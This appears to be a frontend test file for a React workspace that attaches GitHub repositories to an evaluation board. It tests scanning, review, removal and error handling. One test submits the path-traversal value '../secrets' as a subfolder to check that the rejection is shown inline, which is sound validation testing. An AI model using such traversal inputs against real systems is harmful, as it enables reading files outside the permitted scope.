import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import type { ReactNode } from "react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import * as settingsSections from "@/app/(app)/settings/settings-sections";
import { DatasetRequestError } from "@/data/dataset-client";
import * as eddClient from "@/data/edd-client";
import type { EddBoard } from "@/data/edd-client";
import * as evalPlannerClient from "@/data/eval-planner-client";
import * as refinementClient from "@/data/refinement-client";
import { refinementKeys } from "@/data/refinement-client";
import * as statusClient from "@/data/refinement-status-client";
import { createQueryClient } from "@/lib/query-client";
import { loads, loadsSent, visitFresh } from "@/test/beacons";
import { markCases } from "@/test/mark-cases";

import { eddKeys, eddPreviewKeys, eddRepoWriteFilter } from "./edd-types";
import { EddWorkspace } from "./edd-workspace";

// Next re-renders `useSearchParams` readers when page code calls history.replaceState, as here.
const urlListeners = vi.hoisted(() => new Set<() => void>());
const routerPush = vi.hoisted(() => vi.fn());
const useRepoSources = vi.hoisted(() => vi.fn());
vi.mock("@/components/repo-imports", () => ({ useRepoSources }));
vi.mock("next/navigation", async () => {
  const { useSyncExternalStore } = await import("react");
  /** Subscribe to the URL writes the patched history reports. */
  const subscribe = (listener: () => void) => { urlListeners.add(listener); return () => { urlListeners.delete(listener); }; };
  return {
    useRouter: () => ({ push: routerPush }),
    useSearchParams: () => new URLSearchParams(useSyncExternalStore(subscribe, () => window.location.search)),
  };
});
const replaceState = window.history.replaceState.bind(window.history);

const USER_ID = "user-edd-1";
const REPO_SOURCE_ID = "ee5247d1-8c14-453b-aa9e-66bb475828a7";
const GENERATE = "Generate board from repos";
const ATTACHED_REPO = {
  id: "example-payments", name: "example/payments", source_kind: "tree", role: "target_repo", notes: "",
  source_id: REPO_SOURCE_ID, path: REPO_SOURCE_ID + "/branch/topic%2Fui",
  commit_sha: "79f0bcdb43b7043ad7d944ebb953d060356d26617",
  last_scanned_at: "2027-01-01T01:00:00Z",
  discovered: [{ id: "api", label: "Payments API", source_kind: "dockerfile", suggested_node_kind: "http_service" }],
};

/** Build a sample EDD board matching the hosted service document shape. */
function sampleBoard(overrides: Partial<EddBoard> = {}): EddBoard {
  return {
    id: "payments-eval",
    name: "Payments Eval",
    schema_version: 1,
    goal: "Test checkout recovery flows",
    updated_at: "2027-01-01T01:00:00Z",
    graph: {
      nodes: [
        { id: "agent-1", label: "Checkout Agent", kind: "agent", runtime_mode: "planned", seed_strategy: "none" },
        { id: "stripe-db", label: "Billing DB", kind: "data_store", runtime_mode: "seeded_sandbox", seed_strategy: "agent_fake_seed", seed_spec: "10 invoices" },
        { id: "note-1", label: "Architecture Note", kind: "sticky_note", runtime_mode: "planned", seed_strategy: "none" },
      ],
      edges: [
        { id: "e-1", source: "agent-1", target: "stripe-db", kind: "reads_writes", label: "queries invoices" },
      ],
    },
    paths: [
      {
        id: "path-1",
        name: "Primary checkout",
        category: "core_workflow",
        status: "draft",
        trigger: "POST /checkout",
        expected_behavior: "Charges once",
        failure_probes: "Duplicate webhook",
        involved_node_ids: ["agent-1"],
      },
    ],
    iterations: [
      {
        id: "iter-1",
        version: 1,
        phase: "seed",
        model_used: "Frontier",
        created_at: "2027-01-01T00:10:00Z",
        summary: "Seeded initial billing rows",
        what_broke: "Duplicate invoice id",
        fix_plan: "Add unique constraint",
        path_results: { "path-1": "partial" },
        linked_eval_id: "eval-99",
      },
      {
        id: "iter-2",
        version: 2,
        phase: "run_eval",
        model_used: "OSS",
        created_at: "2027-01-01T00:30:00Z",
        summary: "Second pass",
        path_results: { "path-1": "pass" },
      },
    ],
    ...overrides,
  };
}

/** Render `EddWorkspace` at a board and view URL with a fresh query client. */
function renderWorkspace(options?: {
  canWrite?: boolean;
  board?: string;
  view?: string;
  client?: QueryClient;
}) {
  const query = new URLSearchParams({ section: "edd", ...(options?.board && { board: options.board }), ...(options?.view && { view: options.view }) });
  window.history.replaceState(null, "", `/tasks?${query}`);
  const client = options?.client ?? new QueryClient({
    defaultOptions: {
      queries: { retry: false, gcTime: 0 },
      mutations: { retry: false },
    },
  });
  /** Wrap the workspace in a fresh React Query provider. */
  const Wrapper = ({ children }: { children: ReactNode }) => (
    <QueryClientProvider client={client}>{children}</QueryClientProvider>
  );
  return {
    client,
    ...render(
      <EddWorkspace
        userId={USER_ID}
        canWrite={options?.canWrite ?? true}
      />,
      { wrapper: Wrapper },
    ),
  };
}

beforeEach(() => {
  routerPush.mockReset();
  useRepoSources.mockReset().mockReturnValue({
    lookupState: "ready",
    data: [{
      source_id: REPO_SOURCE_ID, full_name: "example/payments", installation_id: 42, github_repo_id: 77,
      default_branch: "main", manifest_path: "se.toml", created_at: "2027-01-01T00:00:00Z",
      snapshot: null, snapshot_stale_at: null, benchmarks: [],
    }],
  });
  window.history.replaceState = (...args: Parameters<History["replaceState"]>) => { replaceState(...args); urlListeners.forEach((listener) => listener()); };
  vi.spyOn(statusClient, "fetchRefinementStatus").mockResolvedValue({ configured: true });
  vi.spyOn(eddClient, "fetchEddTemplates").mockResolvedValue({
    templates: [
      { id: "blank", name: "Blank / Undecided" },
      { id: "react_loop", name: "ReAct / Tool-Loop Agent" },
    ],
  });
  vi.spyOn(eddClient, "fetchEddBoards").mockResolvedValue({
    boards: [{ id: "payments-eval", name: "Payments Eval", updated_at: "2027-01-01T01:00:00Z" }],
  });
  vi.spyOn(eddClient, "fetchEddBoard").mockResolvedValue(sampleBoard());
  vi.spyOn(refinementClient, "fetchEvalArtifacts").mockResolvedValue({
    items: [],
    counts: { "eval-plans": 0, edd: 0, "state-packs": 0, "eval-builds": 0, total: 0 },
    next: null,
  });
  Object.defineProperty(navigator, "clipboard", {
    configurable: true,
    value: { writeText: vi.fn().mockResolvedValue(undefined) },
  });
});

afterEach(() => {
  cleanup();
  window.history.replaceState = replaceState;
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
});

describe("EddWorkspace", () => {
  it("scans a GitHub branch and displays the stored attachment", async () => {
    const attached = sampleBoard({ repos: [ATTACHED_REPO] });
    const scan = vi.spyOn(eddClient, "scanEddRepo").mockImplementation(async () => {
      vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(attached);
      return attached;
    });

    renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    fireEvent.change(panel.getByLabelText("Branch"), { target: { value: " topic/ui " } });
    fireEvent.click(panel.getByRole("button", { name: "Scan GitHub repo" }));

    expect(await panel.findByText("1 discovered item")).toBeVisible();
    expect(panel.getByText("topic/ui")).toBeVisible();
    expect(scan).toHaveBeenCalledWith("payments-eval", { repo_source_id: REPO_SOURCE_ID, ref: "topic/ui" });
  });

  it("scans a GitHub nested subfolder with inner spaces and displays the stored attachment", /** Preserve slashes and spaces while trimming outer blanks. */ async () => {
    const folder = "services/pay ments/v2";
    const attached = sampleBoard({
      repos: [{
        ...ATTACHED_REPO,
        path: `${REPO_SOURCE_ID}/branch/topic%2Fui/services/pay%20ments/v2`,
      }],
    });
    const read = vi.mocked(eddClient.fetchEddBoard);
    const scan = vi.spyOn(eddClient, "scanEddRepo").mockImplementation(async () => {
      read.mockResolvedValue(attached);
      return attached;
    });

    renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    fireEvent.change(panel.getByLabelText("Branch"), { target: { value: " topic/ui " } });
    fireEvent.change(panel.getByLabelText("Subfolder"), { target: { value: `  ${folder}  ` } });
    fireEvent.click(panel.getByRole("button", { name: "Scan GitHub repo" }));

    expect(await panel.findByText(folder)).toBeVisible();
    expect(panel.getByText("topic/ui")).toBeVisible();
    expect(scan).toHaveBeenCalledExactlyOnceWith("payments-eval", {
      repo_source_id: REPO_SOURCE_ID,
      ref: "topic/ui",
      folder,
    });
    const generate = vi.spyOn(eddClient, "generateEddBoard").mockResolvedValue(attached);
    fireEvent.click(panel.getByRole("button", { name: GENERATE }));
    const review = within(screen.getByRole("dialog", { name: GENERATE }));
    expect(review.getByRole("listitem")).toHaveTextContent(/example\/payments.*topic\/ui.*services\/pay ments\/v2/);
    fireEvent.click(review.getByRole("button", { name: "Confirm generation" }));
    await waitFor(() => expect(generate).toHaveBeenCalledExactlyOnceWith("payments-eval", {
      repos: [{ repo_source_id: REPO_SOURCE_ID, ref: "topic/ui", folder }],
    }));
  });

  it("omits a blank or whitespace-only Subfolder from the scan request", /** Keep root scans free of empty folder keys. */ async () => {
    const attached = sampleBoard({ repos: [{ ...ATTACHED_REPO, path: `${REPO_SOURCE_ID}/default` }] });
    const scan = vi.spyOn(eddClient, "scanEddRepo").mockResolvedValue(attached);

    renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    const subfolder = panel.getByLabelText("Subfolder");
    expect(subfolder).toHaveAttribute("placeholder", "Repository root");
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    fireEvent.change(panel.getByLabelText("Branch"), { target: { value: "   " } });
    fireEvent.change(subfolder, { target: { value: "   " } });
    fireEvent.click(panel.getByRole("button", { name: "Scan GitHub repo" }));

    await waitFor(() => expect(scan).toHaveBeenCalledExactlyOnceWith("payments-eval", {
      repo_source_id: REPO_SOURCE_ID,
    }));
  });

  it("shows a rejected Subfolder path 422 inline and keeps the form editable", /** Surface backend path validation errors. */ async () => {
    const scan = vi.spyOn(eddClient, "scanEddRepo").mockRejectedValue(
      new DatasetRequestError("Invalid repository path, branch or archive.", 422),
    );

    renderWorkspace({ view: "paths" });
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    fireEvent.change(panel.getByLabelText("Subfolder"), { target: { value: "../secrets" } });
    fireEvent.click(panel.getByRole("button", { name: "Scan GitHub repo" }));

    expect(await panel.findByRole("alert")).toHaveTextContent("Invalid repository path, branch or archive.");
    expect(scan).toHaveBeenCalledExactlyOnceWith("payments-eval", {
      repo_source_id: REPO_SOURCE_ID,
      folder: "../secrets",
    });
    expect(panel.getByLabelText("Subfolder")).toBeEnabled();
    expect(panel.getByRole("button", { name: "Scan GitHub repo" })).toBeEnabled();
    expect(screen.getByLabelText("Path name")).toBeEnabled();
  });

  it("blocks scanning with a Subfolder when the selected connection is stale or removed", /** Keep stale selections from submitting. */ async () => {
    const available = useRepoSources.getMockImplementation()!();
    const scan = vi.spyOn(eddClient, "scanEddRepo");
    const retry = vi.fn();
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos: [ATTACHED_REPO] }));

    const { rerender } = renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    fireEvent.change(panel.getByLabelText("Subfolder"), { target: { value: "services/payments" } });

    useRepoSources.mockReturnValue({
      ...available,
      lookupState: "failed",
      isError: true,
      error: new Error("Lookup failed"),
      refetch: retry,
    });
    rerender(<EddWorkspace userId={USER_ID} canWrite />);
    expect(panel.getByRole("button", { name: GENERATE })).toBeDisabled();
    expect(panel.getByRole("alert")).toHaveTextContent("Lookup failed");

    useRepoSources.mockReturnValue({ lookupState: "ready", data: [] });
    rerender(<EddWorkspace userId={USER_ID} canWrite />);
    const submit = panel.getByRole("button", { name: "Scan GitHub repo" });
    expect(submit).toBeDisabled();
    fireEvent.submit(submit.closest("form")!);
    expect(scan).not.toHaveBeenCalled();
  });

  it("reviews every connected selection and generates the whole board after confirmation", /** Distinguish branches from folders. */ async () => {
    const user = userEvent.setup();
    const second = { ...ATTACHED_REPO, id: "second", path: REPO_SOURCE_ID + "/default/services/pay%20ments" };
    const board = sampleBoard({ repos: [{ ...ATTACHED_REPO, name: "example/old" }, second] });
    const read = vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(board);
    const saved = { ...board, repos: [ATTACHED_REPO, second] };
    const generate = vi.spyOn(eddClient, "generateEddBoard").mockImplementation(/** Return the saved board on refresh. */ async () => {
      read.mockResolvedValue(saved);
      return saved;
    });
    renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    const opener = panel.getByRole("button", { name: GENERATE });
    opener.focus();
    await user.keyboard("{Enter}");
    const dialog = within(screen.getByRole("dialog", { name: GENERATE }));
    expect(dialog.getByRole("button", { name: "Cancel" })).toHaveFocus();
    await user.tab({ shift: true });
    expect(dialog.getByRole("button", { name: "Confirm generation" })).toHaveFocus();
    await user.keyboard("{Escape}");
    expect(opener).toHaveFocus();
    fireEvent.click(opener);
    const review = within(screen.getByRole("dialog", { name: GENERATE }));
    const rows = review.getAllByRole("listitem");
    expect(rows).toHaveLength(2);
    expect(rows[0]).toHaveTextContent(/example\/payments.*topic\/ui/);
    expect(rows[0]).toHaveTextContent("Repository root");
    expect(rows[1]).toHaveTextContent(/example\/payments.*Default branch.*services\/pay ments/);
    expect(generate).not.toHaveBeenCalled();
    fireEvent.click(review.getByRole("button", { name: "Confirm generation" }));
    await waitFor(() => expect(panel.queryByText("example/old")).not.toBeInTheDocument());
    expect(generate).toHaveBeenCalledExactlyOnceWith("payments-eval", { repos: [
      { repo_source_id: REPO_SOURCE_ID, ref: "topic/ui" },
      { repo_source_id: REPO_SOURCE_ID, folder: "services/pay ments" },
    ] });
    expect(read).toHaveBeenCalledTimes(2);
  });

  it("holds the review through verification and requires a new review after a rename", /** Retained cache cannot authorize generation. */ async () => {
    const available = useRepoSources.getMockImplementation()!();
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos: [ATTACHED_REPO] }));
    const { rerender } = renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    const opener = panel.getByRole("button", { name: GENERATE });
    fireEvent.click(opener);
    const dialog = within(screen.getByRole("dialog", { name: GENERATE }));
    const confirm = dialog.getByRole("button", { name: "Confirm generation" });
    confirm.focus();
    const retry = vi.fn();
    for (const lookupState of ["waiting", "failed"]) {
      useRepoSources.mockReturnValue({ ...available, lookupState, isError: true, error: new Error("Lookup failed"), refetch: retry });
      rerender(<EddWorkspace userId={USER_ID} canWrite />);
      expect(opener).toBeDisabled();
      expect(confirm).toBeDisabled();
      expect(dialog.getByRole("button", { name: "Cancel" })).toHaveFocus();
      expect(dialog.getByRole("listitem")).toHaveTextContent("example/payments");
      expect(dialog.getByRole(lookupState === "waiting" ? "status" : "alert")).toBeVisible();
    }
    const retryButton = dialog.getByRole("button", { name: "Retry" });
    retryButton.focus();
    fireEvent.click(retryButton);
    expect(retry).toHaveBeenCalledOnce();
    useRepoSources.mockReturnValue(available);
    rerender(<EddWorkspace userId={USER_ID} canWrite />);
    expect(confirm).toBeEnabled();
    expect(dialog.getByRole("button", { name: "Cancel" })).toHaveFocus();
    useRepoSources.mockReturnValue({ ...available, data: [{ ...available.data[0], full_name: "example/renamed" }] });
    rerender(<EddWorkspace userId={USER_ID} canWrite />);
    expect(confirm).toBeDisabled();
    expect(dialog.getByRole("alert")).toHaveTextContent(/review/i);
    fireEvent.click(dialog.getByRole("button", { name: "Cancel" }));
    fireEvent.click(opener);
    expect(within(screen.getByRole("dialog")).getByRole("listitem")).toHaveTextContent("example/renamed");
  });

  it.each([
    [REPO_SOURCE_ID, "branch/other"],
    [REPO_SOURCE_ID, "branch/topic%2Fui/sub"],
    ["f9ab880b-bc77-4608-9cf9-e7fd5163c832", "branch/topic%2Fui"],
  ])("rejects a new selection %s/%s during review", /** Board refresh changes one field. */ async (sourceId, path) => {
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos: [ATTACHED_REPO] }));
    const { client } = renderWorkspace();
    fireEvent.click(await screen.findByRole("button", { name: GENERATE }));
    const confirm = screen.getByRole("button", { name: "Confirm generation" });
    expect(confirm).toBeEnabled();
    const available = useRepoSources.getMockImplementation()!();
    useRepoSources.mockReturnValue({ ...available, data: [{ ...available.data[0], source_id: sourceId }] });
    client.setQueryData(eddKeys.board(USER_ID, "payments-eval"), sampleBoard({
      repos: [{ ...ATTACHED_REPO, source_id: sourceId, path: sourceId + "/" + path }],
    }));
    await waitFor(() => expect(confirm).toBeDisabled());
    expect(screen.getByRole("alert")).toHaveTextContent(/review/i);
  });

  it("helps a writer reduce an oversized generation request after a validation refusal", /** Exercise the client's array-shaped 422 response. */ async () => {
    const repos = Array.from({ length: 21 }, /** Attach distinct branches of one source. */ (_, i) => ({
      ...ATTACHED_REPO, id: `repo-${i}`, path: `${REPO_SOURCE_ID}/branch/item-${i}`,
    }));
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos }));
    vi.stubGlobal("fetch", vi.fn().mockResolvedValue(Response.json({
      detail: [{ type: "value_error", loc: ["body", "repos"], msg: "Value error, Too many repository and branch combinations." }],
    }, { status: 422 })));
    renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.click(panel.getByRole("button", { name: GENERATE }));
    fireEvent.click(screen.getByRole("button", { name: "Confirm generation" }));
    expect(await panel.findByRole("alert")).toHaveTextContent(/remove.*20.*branch/i);
    expect(panel.getByRole("button", { name: "Remove repo example/payments, item-20" })).toBeEnabled();
  });

  it("keeps a specific scan refusal when generation returns 422", /** Preserve an actionable server message. */ async () => {
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos: [ATTACHED_REPO] }));
    vi.stubGlobal("fetch", vi.fn().mockResolvedValue(Response.json({
      detail: "Invalid repository path, branch or archive.",
    }, { status: 422 })));
    renderWorkspace();
    fireEvent.click(await screen.findByRole("button", { name: GENERATE }));
    fireEvent.click(screen.getByRole("button", { name: "Confirm generation" }));
    expect(await screen.findByRole("alert")).toHaveTextContent("Invalid repository path, branch or archive.");
  });

  it("confirms removal of a legacy attachment and refreshes the board and list", async () => {
    const legacy = { id: "portable-fixture", name: "Portable fixture", role: "template", path: "fixture", discovered: [] };
    const defaultScope = {
      ...ATTACHED_REPO, id: "example-payments-2", path: REPO_SOURCE_ID + "/default/services/pay%20ments", discovered: [],
    };
    const updated = sampleBoard({ repos: [defaultScope, ATTACHED_REPO] });
    const read = vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos: [defaultScope, legacy, ATTACHED_REPO] }));
    const list = vi.mocked(eddClient.fetchEddBoards);
    const remove = vi.spyOn(eddClient, "removeEddRepo").mockImplementation(async () => {
      read.mockResolvedValue(updated);
      return updated;
    });
    const { client } = renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));

    expect(panel.getByText("Default branch")).toBeVisible();
    expect(panel.getByText("services/pay ments")).toBeVisible();
    expect(panel.getByRole("button", { name: GENERATE })).toBeDisabled();
    expect(panel.getByText(/Portable fixture.*GitHub/)).toBeVisible();
    const removeButton = panel.getByRole("button", { name: "Remove repo Portable fixture" });
    fireEvent.click(removeButton);
    fireEvent.click(within(screen.getByRole("dialog", { name: "Remove repository" })).getByRole("button", { name: "Cancel" }));
    expect(remove).not.toHaveBeenCalled();
    fireEvent.click(removeButton);
    fireEvent.click(within(screen.getByRole("dialog", { name: "Remove repository" })).getByRole("button", { name: "Confirm removal" }));
    await waitFor(() => expect(panel.queryByText("Portable fixture")).not.toBeInTheDocument());
    expect(panel.getByRole("button", { name: GENERATE })).toBeEnabled();

    expect(remove).toHaveBeenCalledWith("payments-eval", "portable-fixture");
    expect(client.getQueryData(eddKeys.board(USER_ID, "payments-eval"))).toEqual(updated);
    expect(read).toHaveBeenCalledTimes(2);
    expect(list).toHaveBeenCalledTimes(2);
  });

  it("leaves a disconnected attachment removable", async () => {
    const available = useRepoSources.getMockImplementation()!();
    useRepoSources.mockReturnValue({ lookupState: "ready", data: [] });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos: [ATTACHED_REPO] }));
    const { rerender } = renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));

    expect(panel.getByRole("button", { name: "Scan GitHub repo" })).toBeDisabled();
    expect(panel.getByRole("button", { name: "Remove repo example/payments, topic/ui" })).toBeEnabled();
    expect(panel.getByRole("button", { name: GENERATE })).toBeDisabled();
    expect(panel.getByText(/example\/payments.*connected/)).toBeVisible();

    const replacement = { ...available.data[0], source_id: "f9ab880b-bc77-4608-9cf9-e7fd5163c832" };
    useRepoSources.mockReturnValue({ ...available, data: [replacement] });
    rerender(<EddWorkspace userId={USER_ID} canWrite />);
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: replacement.source_id } });
    expect(panel.getByRole("button", { name: "Scan GitHub repo" })).toBeEnabled();
    expect(panel.getByRole("button", { name: GENERATE })).toBeDisabled();
    expect(panel.getByRole("alert")).toHaveTextContent(/remove.*attachment.*scan/i);
    fireEvent.click(panel.getByRole("button", { name: "Remove repo example/payments, topic/ui" }));
    expect(screen.getByRole("dialog")).toHaveTextContent("Remove example/payments, topic/ui from this board?");
  });

  it("offers Retry in the panel when the GitHub source lookup fails", async () => {
    const available = useRepoSources.getMockImplementation()!();
    const retry = vi.fn();
    useRepoSources.mockReturnValue({ lookupState: "waiting", isPending: true });
    const { rerender } = renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    expect(panel.getByText("Loading GitHub repositories…")).toBeVisible();
    expect(panel.getByRole("button", { name: "Scan GitHub repo" })).toBeDisabled();

    useRepoSources.mockReturnValue({ lookupState: "failed", isError: true, error: new Error("Connection lookup failed"), refetch: retry });
    rerender(<EddWorkspace userId={USER_ID} canWrite />);
    expect(panel.getByRole("alert")).toHaveTextContent("Connection lookup failed");
    fireEvent.click(panel.getByRole("button", { name: "Retry" }));
    expect(retry).toHaveBeenCalledOnce();

    useRepoSources.mockReturnValue(available);
    rerender(<EddWorkspace userId={USER_ID} canWrite />);
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    expect(panel.getByRole("button", { name: "Scan GitHub repo" })).toBeEnabled();
  });

  it("keeps keyboard focus inside the removal confirmation", async () => {
    const user = userEvent.setup();
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos: [ATTACHED_REPO] }));
    renderWorkspace();
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    const opener = panel.getByRole("button", { name: "Remove repo example/payments, topic/ui" });
    opener.focus();
    await user.keyboard("{Enter}");

    const dialog = within(screen.getByRole("dialog", { name: "Remove repository" }));
    const cancel = dialog.getByRole("button", { name: "Cancel" });
    const confirm = dialog.getByRole("button", { name: "Confirm removal" });
    expect(cancel).toHaveFocus();
    await user.tab({ shift: true });
    expect(confirm).toHaveFocus();
    await user.tab();
    expect(cancel).toHaveFocus();
    await user.keyboard("{Escape}");
    expect(screen.queryByRole("dialog", { name: "Remove repository" })).not.toBeInTheDocument();
    expect(opener).toHaveFocus();
  });

  it.each([
    [404, "Repository source not found", /Repository source not found/],
    [409, "Refinement did not accept the request.", /Review the board and repository selection/],
    [429, "Repository scans are busy. Try again later.", /Repository scans are busy/],
    [503, "GitHub App is unavailable", /Refinement is unavailable/],
  ])("shows the %s scan refusal inline and leaves the board editable", async (status, message, shown) => {
    const read = vi.mocked(eddClient.fetchEddBoard);
    const scan = vi.spyOn(eddClient, "scanEddRepo").mockRejectedValue(new DatasetRequestError(message, status));
    renderWorkspace({ view: "paths" });
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    fireEvent.click(panel.getByRole("button", { name: "Scan GitHub repo" }));

    expect(await panel.findByRole("alert")).toHaveTextContent(shown);
    expect(scan).toHaveBeenCalledExactlyOnceWith("payments-eval", { repo_source_id: REPO_SOURCE_ID });
    expect(read).toHaveBeenCalledTimes(status === 404 || status === 409 ? 2 : 1);
    expect(screen.getByLabelText("Path name")).toBeEnabled();
    expect(panel.getByRole("button", { name: "Scan GitHub repo" })).toBeEnabled();
  });

  it.each(["current board", "another board"])("holds the write lock through conflict recovery when viewing %s", { timeout: 1000 }, async (view) => {
    const first = sampleBoard({ repos: [ATTACHED_REPO] });
    const second = sampleBoard({ id: "alerts-eval", name: "Alerts Eval" });
    const refusal = Promise.withResolvers<EddBoard>();
    const refresh = Promise.withResolvers<EddBoard>();
    const read = vi.mocked(eddClient.fetchEddBoard)
      .mockResolvedValueOnce(first)
      .mockImplementation((id) => id === first.id ? refresh.promise : Promise.resolve(second));
    vi.mocked(eddClient.fetchEddBoards).mockResolvedValue({ boards: [first, second] });
    vi.spyOn(eddClient, "removeEddRepo").mockReturnValue(refusal.promise);
    const { client } = renderWorkspace({ view: "paths", client: createQueryClient() });
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));
    fireEvent.click(panel.getByRole("button", { name: "Remove repo example/payments, topic/ui" }));
    fireEvent.click(within(screen.getByRole("dialog", { name: "Remove repository" })).getByRole("button", { name: "Confirm removal" }));
    await panel.findByText("Updating repositories…");

    const picker = screen.getByLabelText("EDD board");
    if (view === "another board") {
      fireEvent.change(picker, { target: { value: second.id } });
      expect(await screen.findByLabelText("Path name")).toBeEnabled();
    }
    await act(async () => refusal.reject(new DatasetRequestError("Board changed.", 409)));
    expect(read.mock.calls.filter(([id]) => id === first.id)).toHaveLength(2);
    expect(client.isMutating()).toBe(1);
    if (view === "current board") {
      expect(screen.getByLabelText("Path name")).toBeDisabled();
      fireEvent.change(picker, { target: { value: second.id } });
      expect(await screen.findByLabelText("Path name")).toBeEnabled();
    }

    fireEvent.change(picker, { target: { value: first.id } });
    expect(await screen.findByLabelText("Path name")).toBeDisabled();
    expect(screen.getByRole("button", { name: "Remove repo example/payments, topic/ui" })).toBeDisabled();
    await act(async () => refresh.resolve(sampleBoard({ paths: [{ id: "new-path", name: "Path from another session" }] })));
    expect(await screen.findByDisplayValue("Path from another session")).toBeEnabled();
    expect(await screen.findByRole("alert")).toHaveTextContent("Board changed.");
  });

  it("shows the attached repository details without write actions in read-only mode", async () => {
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(sampleBoard({ repos: [ATTACHED_REPO] }));
    renderWorkspace({ canWrite: false });
    const panel = within(await screen.findByRole("region", { name: "Repositories" }));

    expect(panel.getByText("example/payments")).toBeVisible();
    expect(panel.getByText("topic/ui")).toBeVisible();
    expect(panel.getByText("1 discovered item")).toBeVisible();
    expect(panel.queryByRole("button")).not.toBeInTheDocument();
    expect(panel.queryByLabelText("GitHub repository")).not.toBeInTheDocument();
    expect(panel.queryByLabelText("Branch")).not.toBeInTheDocument();
    expect(panel.queryByLabelText("Subfolder")).not.toBeInTheDocument();
    expect(useRepoSources).toHaveBeenCalledWith(false);
  });

  it("links the empty GitHub picker to the repository settings route", async () => {
    useRepoSources.mockReturnValue({ lookupState: "ready", data: [] });
    vi.spyOn(settingsSections, "settingsSectionHref").mockReturnValue("/settings/repositories");
    renderWorkspace();

    expect(await screen.findByRole("link", { name: "Settings → Repositories" })).toHaveAttribute("href", "/settings/repositories");
  });

  it("blocks repository writes until path, seed and iteration drafts are saved or discarded", async () => {
    const board = sampleBoard({ repos: [ATTACHED_REPO] });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(board);
    const log = vi.spyOn(eddClient, "logEddIteration").mockResolvedValue(board);
    renderWorkspace({ view: "paths" });
    const path = await screen.findByLabelText("Path name");
    const panel = within(screen.getByRole("region", { name: "Repositories" }));
    const remove = panel.getByRole("button", { name: "Remove repo example/payments, topic/ui" });
    const scan = panel.getByRole("button", { name: "Scan GitHub repo" });
    fireEvent.change(panel.getByLabelText("GitHub repository"), { target: { value: REPO_SOURCE_ID } });
    expect(scan).toBeEnabled();

    fireEvent.change(path, { target: { value: "Unsaved path" } });
    fireEvent.click(screen.getByRole("button", { name: "Seed First" }));
    expect(panel.getByText("Save or discard unsaved board edits before changing repositories.")).toBeVisible();
    expect(panel.getByRole("button", { name: GENERATE })).toBeDisabled();
    expect(remove).toBeDisabled();
    expect(scan).toBeDisabled();
    fireEvent.change(screen.getByLabelText("Fake Data Specification"), { target: { value: "Seed draft" } });
    fireEvent.click(screen.getByRole("button", { name: /^Paths & Probes\b/ }));
    expect(screen.getByLabelText("Path name")).toHaveValue("Unsaved path");
    fireEvent.click(screen.getByRole("button", { name: "Discard" }));
    expect(remove).toBeDisabled();
    fireEvent.click(screen.getByRole("button", { name: "Seed First" }));
    fireEvent.click(screen.getByRole("button", { name: "Discard" }));
    expect(remove).toBeEnabled();

    fireEvent.click(screen.getByRole("button", { name: /^Agent Loop & QA\b/ }));
    const model = screen.getByLabelText("Model / Harness");
    fireEvent.change(model, { target: { value: "Reusable harness" } });
    expect(remove).toBeDisabled();
    fireEvent.change(screen.getByLabelText("Summary"), { target: { value: "First iteration" } });
    fireEvent.click(screen.getByRole("button", { name: "Log iteration" }));
    await waitFor(() => expect(remove).toBeEnabled());
    expect(log).toHaveBeenCalledTimes(1);
    expect(model).toHaveValue("Reusable harness");
    fireEvent.change(model, { target: { value: "Draft harness" } });
    expect(remove).toBeDisabled();
    fireEvent.click(screen.getByRole("button", { name: "Discard iteration draft" }));
    expect(model).toHaveValue("Reusable harness");
    expect(remove).toBeEnabled();
  });

  it.each(["Model / Harness", "Outcome for Primary checkout"])("allows repository removal after restoring %s to its saved value", async (field) => {
    const board = sampleBoard({ repos: [ATTACHED_REPO] });
    vi.mocked(eddClient.fetchEddBoard).mockResolvedValue(board);
    vi.spyOn(eddClient, "logEddIteration").mockResolvedValue(board);
    renderWorkspace({ view: "agent" });
    const model = await screen.findByLabelText("Model / Harness");
